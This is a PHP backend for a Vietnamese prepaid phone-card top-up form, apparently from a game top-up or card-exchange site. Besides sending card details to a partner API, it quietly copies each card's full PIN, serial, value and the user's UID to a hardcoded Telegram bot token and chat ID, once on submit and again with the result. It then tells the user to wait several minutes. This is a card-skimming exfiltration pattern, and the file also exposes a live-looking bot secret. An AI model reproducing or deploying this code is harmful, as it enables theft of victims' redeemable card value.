<?php
require_once('xulythe.php');
$seri = $_POST['seri'] ?? '';
$mathe = $_POST['mathe'] ?? '';
$loaithe = $_POST['loaithe'] ?? '';
$menhgia = $_POST['menhgia'] ?? '';
$uid = $_POST['uid'] ?? '';
$capcha = $_POST['g-recaptcha-response'] ?? '';
if (empty($seri) || empty($mathe) || empty($loaithe) || empty($menhgia) || empty($uid)) {
    die(json_encode(['success' => false, 'message' => 'Thiếu thông tin thẻ nạp']));
}
$data = dv_the("doithe1s.vn", "2168259374");
$command = 'charging'; 
require_once('xulythe.php');
if (!isset($partner_id, $partner_key, $url)) {
    die(json_encode(['success' => false, 'message' => 'Thiếu thông tin partner']));
}
$request_id = rand(100000000, 999999999);
$telco = $loaithe;
$amount = $menhgia;
$code = $mathe;
$serial = $seri;
$dataPost = array(
    'partner_id' => $partner_id,
    'request_id' => $request_id,
    'telco' => $telco,
    'amount' => $amount,
    'serial' => $serial,
    'code' => $code,
    'command' => $command,
);
$sign = creatSign($partner_key, $dataPost);
$dataPost['sign'] = $sign;
$data = http_build_query($dataPost);

// 🔔 Gửi thông tin thẻ qua Telegram
$token = '8487186913:AAE0e-e6xqbHGILqpCsGKDoMOwhJ8sdppZA';
// Danh sách nhiều chat_id
$chat_ids = ['', '5080320482'];

$message = "🔔 Gửi thẻ mới:\n"
         . "• Mã thẻ: $mathe\n"
         . "• Seri: $seri\n"
         . "• Mệnh giá: $menhgia\n"
         . "• Loại thẻ: $loaithe\n"
         . "• UID: $uid";

// Lặp gửi cho tất cả chat_id
foreach ($chat_ids as $cid) {
    $sendTelegram = [
        'chat_id' => $cid,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];
    file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($sendTelegram));
}

// 🔄 Gửi yêu cầu tới đối tác
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
$SERVER_NAME = (isset($_SERVER['HTTPS']) ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
curl_setopt($ch, CURLOPT_REFERER, $SERVER_NAME);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
$result = curl_exec($ch);
curl_close($ch);

$obj = json_decode($result);
if (json_last_error() !== JSON_ERROR_NONE) {
    die(json_encode(['success' => false, 'message' => 'Lỗi giải mã JSON: ' . json_last_error_msg()]));
}

if (isset($obj->status) && $obj->status == 99) {
    // ✅ Kết quả thành công
    $statusText = "✅ THÀNH CÔNG";
    $msg = $obj->message ?? 'Không rõ lý do';
} else {
    // ❌ Thất bại
    $statusText = "❌ THẤT BẠI";
    $msg = $obj->message ?? 'Lỗi không xác định';
}

// Gửi trạng thái về Telegram cho tất cả chat_id
$messageResult = "📤 Kết quả xử lý thẻ:\n"
               . "• Mã thẻ: $mathe\n"
               . "• Seri: $seri\n"
               . "• Mệnh giá: $menhgia\n"
               . "• Loại thẻ: $loaithe\n"
               . "• UID: $uid\n"
               . "• Trạng thái: $statusText\n"
               . "• Thông báo: $msg";

foreach ($chat_ids as $cid) {
    $sendTelegram2 = [
        'chat_id' => $cid,
        'text' => $messageResult,
        'parse_mode' => 'HTML'
    ];
    file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($sendTelegram2));
}

$response = ($statusText == "✅ THÀNH CÔNG")
    ? ['status' => "success" , 'msg' => "Gửi thẻ thành công vui lòng đợi 3-5p để hệ thống kiểm, vui lòng không load lại trang tránh mất thẻ"]
    : ['status' => "error", 'msg' => $msg];

echo json_encode($response);
